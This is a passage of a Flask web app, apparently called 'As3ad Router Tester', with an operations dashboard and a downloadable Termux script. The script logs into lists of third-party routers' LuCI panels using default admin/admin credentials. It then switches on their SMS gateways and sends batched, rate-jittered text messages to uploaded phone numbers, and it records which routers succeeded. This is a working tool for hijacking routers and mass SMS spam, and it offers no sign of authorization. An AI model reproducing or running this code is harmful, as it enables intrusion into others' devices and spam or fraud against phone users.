  const pct = d.total ? Math.round((d.done / d.total)*100) : 0;
  document.getElementById('prog').style.width = pct + '%';
  let line = d.running ? '🟡 Running' : '⚪ Idle';
  if(d.current_target) line += ' | ' + d.current_target;
  if(d.started_at) line += ' | Started: ' + d.started_at;
  if(d.mode) line += ' | Mode: ' + d.mode;
  if(d.phones_per_batch) line += ' | Batch: ' + d.phones_per_batch;
  document.getElementById('statusLine').innerText = line;
  document.getElementById('btnStart').disabled = !!d.running;
  document.getElementById('btnStop').disabled = !d.running;
}

let pollTimer = null;
function pollStatus(){
  refreshStatus();
  if(pollTimer) clearInterval(pollTimer);
  pollTimer = setInterval(async ()=>{
    await refreshStatus();
    const r = await fetch('/api/status');
    const d = await r.json();
    if(!d.running){
      clearInterval(pollTimer);
      document.getElementById('btnStart').disabled = false;
      document.getElementById('btnStop').disabled = true;
      await loadTargetsList();
    }
  }, 3000);
}

loadTargetsList();
loadPhones();
loadTexts();
refreshStatus();
</script>
</body>
</html>
"""

LOGS_HTML = """
<!DOCTYPE html>
<html lang="en" dir="ltr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad | Operations Log</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&display=swap" rel="stylesheet">
<style>
:root{--bg:#050810;--panel:#0f172a;--primary:#00f0ff;--success:#10b981;--danger:#f43f5e;--warning:#f59e0b;--text:#e2e8f0;--muted:#64748b;--border:#1e293b}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Cairo',sans-serif}
body{background:var(--bg);color:var(--text);min-height:100vh}
.top{background:var(--panel);border-bottom:1px solid var(--border);padding:16px 24px;display:flex;justify-content:space-between;align-items:center}
.brand{font-size:22px;font-weight:900;display:flex;align-items:center;gap:8px}
.brand span{color:var(--primary);filter:drop-shadow(0 0 6px var(--primary))}
.nav-links{display:flex;gap:18px;align-items:center}
.nav-links a{text-decoration:none;font-weight:700;font-size:14px}
.nav-links .home-link{color:var(--primary)}
.nav-links .logout{color:var(--danger)}
.wrap{max-width:1100px;margin:0 auto;padding:28px 18px}
h1{font-size:24px;font-weight:900;margin-bottom:18px}
.info{background:rgba(0,240,255,.05);border:1px solid rgba(0,240,255,.18);border-radius:10px;padding:14px;font-size:13px;line-height:1.7;margin-bottom:16px}
.btn{padding:12px 16px;border:none;border-radius:10px;font-weight:800;cursor:pointer;font-size:13px;display:inline-flex;align-items:center;gap:6px}
.btn-p{background:var(--primary);color:#000}
.btn-w{background:var(--warning);color:#000}
.btn-d{background:var(--danger);color:#fff}
.btn-sm{padding:6px 12px;font-size:12px}
.btns{display:flex;flex-wrap:wrap;gap:10px;margin-bottom:18px}
.log-entry{background:var(--panel);border:1px solid var(--border);border-radius:12px;margin-bottom:10px;overflow:hidden}
.log-entry summary{cursor:pointer;padding:14px 18px;display:flex;align-items:center;gap:12px;list-style:none;flex-wrap:wrap}
.log-entry summary::-webkit-details-marker{display:none}
.log-entry summary::before{content:'▸';color:var(--primary);font-weight:900;transition:.2s;display:inline-block}
.log-entry[open] summary::before{transform:rotate(90deg)}
.log-entry[open] summary{border-bottom:1px solid var(--border)}
.log-entry .seq{color:var(--primary);font-weight:900;font-size:15px;min-width:48px}
.log-entry .target{font-family:monospace;font-size:13px;color:#cbd5e1}
.log-entry .ts{color:var(--muted);font-size:11px;margin-left:auto;font-family:monospace}
.log-entry .mode-badge{display:inline-block;padding:3px 10px;border-radius:20px;font-size:11px;font-weight:900}
.mode-number{background:rgba(0,240,255,.15);color:var(--primary);border:1px solid rgba(0,240,255,.35)}
.mode-text{background:rgba(16,185,129,.15);color:var(--success);border:1px solid rgba(16,185,129,.35)}
.status-badge{display:inline-block;padding:3px 10px;border-radius:20px;font-size:11px;font-weight:900;margin-left:8px}
.status-ok{background:rgba(16,185,129,.15);color:var(--success);border:1px solid rgba(16,185,129,.35)}
.status-partial{background:rgba(245,158,11,.15);color:var(--warning);border:1px solid rgba(245,158,11,.35)}
.status-fail{background:rgba(244,63,94,.15);color:var(--danger);border:1px solid rgba(244,63,94,.35)}
.batch-badge{display:inline-block;padding:3px 10px;border-radius:20px;font-size:11px;font-weight:900;background:rgba(148,163,184,.15);color:#94a3b8;border:1px solid rgba(148,163,184,.3)}
.results-table{width:100%;border-collapse:collapse;font-size:13px}
.results-table th{background:rgba(0,0,0,.3);text-align:left;padding:10px 18px;font-size:12px;color:var(--muted);font-weight:800;border-bottom:1px solid var(--border)}
.results-table td{padding:10px 18px;border-bottom:1px solid rgba(30,41,59,.5);font-family:monospace}
.results-table tr:last-child td{border-bottom:none}
.results-table .ok{color:var(--success);font-weight:900}
.results-table .fail{color:var(--danger);font-weight:900}
.results-table .text-cell{color:#94a3b8;font-family:'Cairo',sans-serif;font-size:13px}
.empty{text-align:center;padding:40px;color:var(--muted);font-size:14px}
</style>
</head>
<body>
<div class="top">
  <div class="brand"><span>⚡</span> As3ad Router Tester</div>
  <div class="nav-links">
    <a href="/" class="home-link">← Back to Dashboard</a>
    <a href="/logout" class="logout">Logout</a>
  </div>
</div>

<div class="wrap">
  <h1>📋 Operations Log</h1>
  <div class="info">
    Every router processed is listed here — showing the exact text sent, to which phone number,
    in which batch, and its status. This page updates live.
  </div>

  <div class="btns">
    <button class="btn btn-p" onclick="loadLogs()">🔄 Refresh</button>
    <button class="btn btn-p" onclick="expandAll()">Expand All</button>
    <button class="btn btn-w" onclick="collapseAll()">Collapse All</button>
    <button class="btn btn-p" onclick="exportLogs()">⬇ Export Logs</button>
    <button class="btn btn-d" onclick="clearLogs()">🗑 Clear Logs</button>
  </div>

  <div class="info" id="logsInfo">Loading...</div>
  <div id="logsContainer"></div>
</div>

<script>
let pollInterval = null;

async function loadLogs(){
  const r = await fetch('/api/logs');
  const d = await r.json();
  const logs = d.logs || [];

  const totalTargets = logs.length;
  const totalSends = logs.reduce((sum, l) => sum + (l.results?.length || 0), 0);
  const totalOk = logs.reduce((sum, l) =>
    sum + (l.results || []).filter(r => r.ok).length, 0);

  document.getElementById('logsInfo').innerHTML =
    `<b>Total:</b> ${totalTargets} router(s) processed | ` +
    `<b>Sends:</b> ${totalSends} | ` +
    `<b style="color:var(--success)">✅ OK:</b> ${totalOk} | ` +
    `<b style="color:var(--danger)">❌ Failed:</b> ${totalSends - totalOk}`;

  const container = document.getElementById('logsContainer');
  if(!logs.length){
    container.innerHTML = '<div class="empty">No operations logged yet. Run a job to populate this page.</div>';
    return;
  }

  // Group logs by target in JS to display them nicely as each batch finishes
  const groupedLogs = {};
  logs.forEach(log => {
    if(!groupedLogs[log.target]) {
      groupedLogs[log.target] = { ...log, allResults: [], completedBatches: new Set() };
    }
    groupedLogs[log.target].ts = log.ts; // latest timestamp
    groupedLogs[log.target].allResults.push(...(log.results || []));
    groupedLogs[log.target].completedBatches.add(log.batch);
    if(log.total_batches) groupedLogs[log.target].total_batches = log.total_batches;
  });

  const displayLogs = Object.values(groupedLogs).sort((a, b) => b.ts.localeCompare(a.ts));

  container.innerHTML = displayLogs.map(log => {
    const results = log.allResults || [];
    const okCount = results.filter(r => r.ok).length;
    const total = results.length;
    let statusClass = 'status-ok';
    if(okCount === 0) statusClass = 'status-fail';
    else if(okCount < total) statusClass = 'status-partial';

    const modeClass = log.mode === 'text' ? 'mode-text' : 'mode-number';
    const modeLabel = log.mode === 'text' ? 'Text' : 'Number';
    const batchInfo = log.total_batches ? `${log.completedBatches.size}/${log.total_batches}` : '';

    const rows = results.map(r =>
      `<tr>
        <td>${r.phone}</td>
        <td class="text-cell">${r.text !== undefined ? '“' + escapeHtml(r.text) + '”' : '-'}</td>
        <td>${r.batch || 1}</td>
        <td>${r.round || 1}</td>
        <td class="${r.ok ? 'ok' : 'fail'}">${r.ok ? '✅ OK' : '❌ FAIL'}</td>
      </tr>`
    ).join('');

    return `<details class="log-entry" open>
      <summary>
        <span class="seq">#${log.seq}</span>
        <span class="target">${log.target}</span>
        <span class="mode-badge ${modeClass}">${modeLabel}</span>
        ${batchInfo ? `<span class="batch-badge">📦 ${batchInfo}</span>` : ''}
        <span class="status-badge ${statusClass}">${okCount}/${total} OK</span>
        <span class="ts">${log.ts}</span>
      </summary>
      <table class="results-table">
        <thead>
          <tr><th>Phone</th><th>Text Sent</th><th>Batch</th><th>Round</th><th>Status</th></tr>
        </thead>
        <tbody>${rows}</tbody>
      </table>
    </details>`;
  }).join('');
}

function escapeHtml(s){
  return String(s).replace(/[&<>"']/g, c => ({
    '&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'
  }[c]));
}

function expandAll(){ document.querySelectorAll('.log-entry').forEach(d => d.open = true); }
function collapseAll(){ document.querySelectorAll('.log-entry').forEach(d => d.open = false); }

async function clearLogs(){
  if(!confirm('Delete all operations logs? This cannot be undone.')) return;
  await fetch('/api/clear-logs', {method:'POST'});
  loadLogs();
}

function exportLogs(){ window.location.href = '/api/export-logs'; }

// Auto-refresh logs every 3 seconds
function startPolling(){
  loadLogs();
  if(pollInterval) clearInterval(pollInterval);
  pollInterval = setInterval(loadLogs, 3000);
}

startPolling();
</script>
</body>
</html>
"""

# ====================== Routes ======================

@app.route("/")
def index():
    if not session.get("logged_in"):
        return redirect(url_for("login"))
    return render_template_string(DASHBOARD_HTML)

@app.route("/logs")
def logs_page():
    if not session.get("logged_in"):
        return redirect(url_for("login"))
    return render_template_string(LOGS_HTML)

@app.route("/login", methods=["GET", "POST"])
def login():
    error = None
    if request.method == "POST":
        if request.form.get("username") == "As3ad" and request.form.get("password") == "As3ad":
            session["logged_in"] = True
            return redirect(url_for("index"))
        error = "Invalid username or password"
    return render_template_string(LOGIN_HTML, error=error)

@app.route("/logout")
def logout():
    session.pop("logged_in", None)
    return redirect(url_for("login"))

# ---------- Targets ----------

@app.route("/api/save-targets", methods=["POST"])
def api_save_targets():
    lines = []
    f = request.files.get("file")
    if f and f.filename:
        content = f.read().decode("utf-8", errors="ignore")
        lines.extend([l.strip() for l in content.splitlines() if l.strip()])
    paste = request.form.get("paste", "")
    if paste:
        lines.extend([l.strip() for l in paste.splitlines() if l.strip()])
    cleaned = []
    for l in lines:
        n = normalize_target(l)
        if n:
            cleaned.append(n)
    cleaned = list(dict.fromkeys(cleaned))
    with open(TARGETS_FILE, "w", encoding="utf-8") as fh:
        fh.write("\n".join(cleaned) + "\n")
    return jsonify({"message": f"Saved {len(cleaned)} targets", "count": len(cleaned)})

@app.route("/api/targets")
def api_targets():
    targets = load_lines(TARGETS_FILE)
    return jsonify({"targets": targets, "checked": list(load_checked())})

# ---------- Phones ----------

@app.route("/api/phones")
def api_phones():
    return jsonify({"phones": load_lines(PHONES_FILE)})

@app.route("/api/save-phones", methods=["POST"])
def api_save_phones():
    data = request.json or {}
    phones = data.get("phones", []) or []
    cleaned = [normalize_phone(p) for p in phones]
    cleaned = [p for p in cleaned if p]
    cleaned = list(dict.fromkeys(cleaned))
    with open(PHONES_FILE, "w", encoding="utf-8") as fh:
        fh.write("\n".join(cleaned) + "\n")
    return jsonify({"message": f"Saved {len(cleaned)} phone(s)", "count": len(cleaned)})

# ---------- Texts ----------

@app.route("/api/texts")
def api_texts():
    return jsonify({"texts": load_lines(TEXTS_FILE)})

@app.route("/api/save-texts", methods=["POST"])
def api_save_texts():
    data = request.json or {}
    texts = data.get("texts", []) or []
    cleaned = [t.strip() for t in texts if t and t.strip()]
    with open(TEXTS_FILE, "w", encoding="utf-8") as fh:
        fh.write("\n".join(cleaned) + "\n")
    return jsonify({"message": f"Saved {len(cleaned)} text(s)", "count": len(cleaned)})

@app.route("/api/clear-texts", methods=["POST"])
def api_clear_texts():
    if os.path.exists(TEXTS_FILE):
        os.remove(TEXTS_FILE)
    return jsonify({"status": "cleared"})

# ---------- Logs ----------

@app.route("/api/logs")
def api_logs():
    ops = load_operations()
    grouped = {}
    for op in ops:
        target = op.get("target")
        if not target: continue
        
        if target not in grouped:
            grouped[target] = {
                "target": target,
                "seq": op.get("seq"),
                "mode": op.get("mode"),
                "ts": op.get("ts"),
                "total_batches": op.get("total_batches", 1),
                "batches_completed": set(),
                "results": []
            }
        
        # Update latest info
        grouped[target]["ts"] = op.get("ts")
        grouped[target]["mode"] = op.get("mode")
        grouped[target]["total_batches"] = max(grouped[target]["total_batches"], op.get("total_batches", 1))
        
        # Add batch info
        if "batch" in op:
            grouped[target]["batches_completed"].add(op["batch"])
            
        grouped[target]["results"].extend(op.get("results", []))

    result = []
    for t, g in grouped.items():
        g["batches_completed"] = len(g["batches_completed"])
        result.append(g)
        
    result.sort(key=lambda x: x["ts"] or "", reverse=True)
    return jsonify({"logs": result})

@app.route("/api/clear-logs", methods=["POST"])
def api_clear_logs():
    if os.path.exists(OPERATIONS_FILE):
        os.remove(OPERATIONS_FILE)
    return jsonify({"status": "cleared"})

@app.route("/api/export-logs")
def api_export_logs():
    if not os.path.exists(OPERATIONS_FILE):
        return "No logs available", 404
    with open(OPERATIONS_FILE, "r", encoding="utf-8") as f:
        content = f.read()
    return Response(
        content,
        mimetype="application/x-ndjson",
        headers={"Content-Disposition": "attachment;filename=operations_log.jsonl"}
    )

# ---------- Job ----------

@app.route("/api/start", methods=["POST"])
def api_start():
    if current_job.get("running"):
        return jsonify({"error": "A job is already running"}), 400
    data = request.json or {}

    raw_phones = data.get("phones", None)
    if raw_phones is None:
        raw_phones = load_lines(PHONES_FILE)
    phones = [normalize_phone(p) for p in raw_phones]
    phones = [p for p in phones if p]
    phones = list(dict.fromkeys(phones))
    if not phones:
        return jsonify({"error": "At least one phone number is required"}), 400

    with open(PHONES_FILE, "w", encoding="utf-8") as fh:
        fh.write("\n".join(phones) + "\n")

    if not os.path.exists(TARGETS_FILE) or not load_lines(TARGETS_FILE):
        return jsonify({"error": "No targets found. Please save targets first"}), 400

    messages_per_ip   = max(1, min(20, int(data.get("messages_per_ip", 1))))
    workers           = max(1, min(8,  int(data.get("workers", 4))))
    delay_min         = max(3,          int(data.get("delay_min", 8)))
    delay_max         = max(delay_min + 1, int(data.get("delay_max", 18)))
    phones_per_batch  = max(1, min(50, int(data.get("phones_per_batch", 5))))
    batch_delay_min   = max(1,          int(data.get("batch_delay_min", 10)))
    batch_delay_max   = max(batch_delay_min + 1, int(data.get("batch_delay_max", 20)))
    selected_targets  = data.get("selected_targets", None)

    t = threading.Thread(
        target=run_job,
        args=(
            phones, messages_per_ip, workers, delay_min, delay_max,
            phones_per_batch, batch_delay_min, batch_delay_max,
            selected_targets
        ),
        daemon=True
    )
    t.start()
    return jsonify({
        "status": "started",
        "phones": len(phones),
        "phones_per_batch": phones_per_batch,
    })

@app.route("/api/stop", methods=["POST"])
def api_stop():
    current_job["stop_requested"] = True
    save_json(JOB_STATUS_FILE, current_job)
    return jsonify({"status": "stopping"})

@app.route("/api/reset", methods=["POST"])
def api_reset():
    for f in (CHECKED_FILE, SUCCESS_FILE, JOB_STATUS_FILE):
        if os.path.exists(f):
            os.remove(f)
    current_job.update({
        "running": False, "stop_requested": False,
        "total": 0, "done": 0, "success": 0, "failed": 0,
        "current_target": "", "started_at": None
    })
    return jsonify({"status": "reset"})

@app.route("/api/status")
def api_status():
    disk = load_json(JOB_STATUS_FILE, {})
    status = {**current_job, **{k: disk.get(k, current_job.get(k)) for k in current_job}}
    status["success"] = load_success_count()
    status["phones_count"] = len(load_lines(PHONES_FILE))
    status["texts_count"] = len(load_lines(TEXTS_FILE))
    already = load_checked()
    all_t = load_lines(TARGETS_FILE)
    remaining = [t for t in all_t if normalize_target(t) not in already]
    if not status.get("running"):
        status["total"] = len(remaining)
        status["done"] = len(already)
        status["mode"] = "text" if load_lines(TEXTS_FILE) else "number"
    return jsonify(status)

@app.route("/api/download-success")
def api_download_success():
    if not os.path.exists(SUCCESS_FILE):
        return "No results available", 404
    with open(SUCCESS_FILE, "r", encoding="utf-8") as f:
        content = f.read()
    return Response(
        content,
        mimetype="text/plain",
        headers={"Content-Disposition": "attachment;filename=sms_success.txt"}
    )

@app.route("/api/termux-script")
def api_termux_script():
    phones = load_lines(PHONES_FILE) or ["+972500000000"]
    texts = load_lines(TEXTS_FILE)
    msg_per = current_job.get("messages_per_ip", 1)
    workers = current_job.get("workers", 4)
    dmin = current_job.get("delay_min", 8)
    dmax = current_job.get("delay_max", 18)
    ppb = current_job.get("phones_per_batch", 5)
    bdmin = current_job.get("batch_delay_min", 10)
    bdmax = current_job.get("batch_delay_max", 20)

    script = f'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# As3ad Router SMS Tester - Termux Version

import os, sys, time, random
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    import requests, urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    print("Please run: pip install requests urllib3")
    sys.exit(1)

PHONES = {json.dumps(phones, ensure_ascii=False)}
TEXTS = {json.dumps(texts, ensure_ascii=False)}
MSG_PER_IP = {msg_per}
WORKERS = {workers}
DELAY_MIN = {dmin}
DELAY_MAX = {dmax}
PHONES_PER_BATCH = {ppb}
BATCH_DELAY_MIN = {bdmin}
BATCH_DELAY_MAX = {bdmax}
ROUTER_USER = "admin"
ROUTER_PASS = "admin"
SMS_USER = "smsuser"
SMS_PASS = "123456"
TARGETS_FILE = "targets.txt"
CHECKED_FILE = "sms_checked.txt"
SUCCESS_FILE = "sms_success.txt"

def normalize(t):
    t = t.strip()
    if not t: return None
    if ":" in t:
        h, p = t.rsplit(":", 1)
        return f"{{h.strip()}}:{{p.strip()}}"
    return f"{{t.strip()}}:443"

def load_lines(path):
    if not os.path.exists(path): return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [l.strip() for l in f if l.strip() and not l.startswith("#")]

def append(path, line):
    with open(path, "a", encoding="utf-8") as f:
        f.write(line + "\\n"); f.flush()
        try: os.fsync(f.fileno())
        except: pass

def load_checked():
    s = set()
    for l in load_lines(CHECKED_FILE):
        k = l.split("|")[0].strip()
        n = normalize(k)
        if n: s.add(n)
    return s

def login(session, host, port):
    for proto in ("https", "http"):
        try:
            base = f"{{proto}}://{{host}}:{{port}}"
            url = f"{{base}}/cgi-bin/luci"
            r = session.post(url,
                data={{"luci_username": ROUTER_USER, "luci_password": ROUTER_PASS}},
                headers={{"Content-Type": "application/x-www-form-urlencoded", "Origin": base, "Referer": url}},
                timeout=12, allow_redirects=False, verify=False)
            if r.status_code in (301, 302):
                loc = r.headers.get("Location", "")
                if "stok=" in loc:
                    return proto, loc.split("stok=")[1].split("/")[0].split(";")[0]
            if r.status_code == 200 and "stok=" in r.url:
                return proto, r.url.split("stok=")[1].split("/")[0]
        except: continue
    return None, None

def enable_gw(session, proto, host, port, stok):
    base = f"{{proto}}://{{host}}:{{port}}"
    url = f"{{base}}/cgi-bin/luci/;stok={{stok}}/admin/services/sms/smsgateway"
    try: session.get(url + "/", timeout=8, verify=False)
    except: pass
    try:
        files = {{
            "cbi.submit": (None, "1"), "cbi.cbe.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.enabled": (None, "1"), "cbid.sms.gateway.username": (None, SMS_USER),
            "cbid.sms.gateway.password": (None, SMS_PASS), "cbi.apply": (None, "Save & Apply")
        }}
        r = session.post(url, files=files, timeout=15, verify=False)
        if r.status_code == 200: return True
    except: pass
    try:
        data = {{
            "cbi.submit": "1", "cbi.cbe.sms.gateway.enabled": "1",
            "cbid.sms.gateway.enabled": "1", "cbid.sms.gateway.username": SMS_USER,
            "cbid.sms.gateway.password": SMS_PASS, "cbi.apply": "Save & Apply"
        }}
        r = session.post(url, data=data,
            headers={{"Content-Type": "application/x-www-form-urlencoded"}}, timeout=15, verify=False)
        if r.status_code == 200: return True
    except: pass
    return False

def send_sms(session, proto, host, port, phone, text):
    url = f"{{proto}}://{{host}}:{{port}}/cgi-bin/sms_send"
    try:
        r = session.get(url, params={{
            "username": SMS_USER, "password": SMS_PASS,
            "number": phone, "text": text
        }}, timeout=12, verify=False)
        return r.status_code == 200
    except: return False

def process(target, seq_num):
    full = normalize(target)
    if not full: return full, False, "INVALID"
    host, port = full.split(":")
    s = requests.Session(); s.verify = False
    proto, stok = login(s, host, port)
    if not stok: return full, False, "LOGIN FAIL"
    if not enable_gw(s, proto, host, port, stok):
        time.sleep(1)
        if not enable_gw(s, proto, host, port, stok):
            return full, False, "GATEWAY FAIL"
    time.sleep(1.2)

    mode = "text" if TEXTS else "number"
    round_texts = []
    for i in range(MSG_PER_IP):
        if TEXTS:
            base = random.choice(TEXTS)
            round_texts.append(f"{{base}} ({{i+1}})" if MSG_PER_IP > 1 else base)
        else:
            round_texts.append(str(seq_num) if MSG_PER_IP == 1 else f"{{seq_num}}-{{i+1}}")

    batches = [PHONES[i:i+PHONES_PER_BATCH] for i in range(0, len(PHONES), PHONES_PER_BATCH)]

    ok_c = 0
    total = 0
    for i, text in enumerate(round_texts):
        for batch_idx, batch in enumerate(batches):
            batch_ok = 0
            for phone in batch:
                total += 1
                if send_sms(s, proto, host, port, phone, text):
                    ok_c += 1
                    batch_ok += 1
                time.sleep(0.5)
            
            # Print progress after every batch
            print(f"  #{{seq_num}} {{full}} | Batch {{batch_idx+1}}/{{len(batches)}} -> {{batch_ok}}/{{len(batch)}} OK")
            
            if batch_idx < len(batches) - 1:
                time.sleep(random.uniform(BATCH_DELAY_MIN, BATCH_DELAY_MAX))
        if i < len(round_texts) - 1:
            time.sleep(random.uniform(DELAY_MIN, DELAY_MAX))

    if ok_c > 0: return full, True, f"SENT {{ok_c}}/{{total}} (id={{seq_num}})"
    return full, False, "SMS FAIL"

def main():
    if not os.path.exists(TARGETS_FILE):
        print("Please create targets.txt first")
        return
    all_t = load_lines(TARGETS_FILE)
    seq_map = {{}}
    for i, t in enumerate(all_t):
        key = normalize(t)
        if key: seq_map[key] = i + 1
    done = load_checked()
    rem = [t for t in all_t if normalize(t) not in done]
    mode = "TEXT ({{}} texts)".format(len(TEXTS)) if TEXTS else "NUMBER"
    print(f"Total: {{len(all_t)}} | Done: {{len(done)}} | Remaining: {{len(rem)}}")
    print(f"Phones: {{len(PHONES)}} | Per batch: {{PHONES_PER_BATCH}} | Msg/ip: {{MSG_PER_IP}} | Mode: {{mode}}")
    if not rem:
        print("Nothing to do.")
        return
    succ = 0
    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        futs = {{ex.submit(process, t, seq_map.get(normalize(t), 0)): t for t in rem}}
        for fut in as_completed(futs):
            t, ok, msg = fut.result()
            append(CHECKED_FILE, t)
            if ok:
                succ += 1
                append(SUCCESS_FILE, f"{{t}} | {{msg}}")
                print(f"[+] {{t}} | {{msg}}")
            else:
                print(f"[-] {{t}} | {{msg}}")
    print(f"\\nFinished | Success: {{succ}}")

if __name__ == "__main__":
    main()
'''
    return Response(
        script,
        mimetype="text/x-python",
        headers={"Content-Disposition": "attachment;filename=router_tester_termux.py"}
    )

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
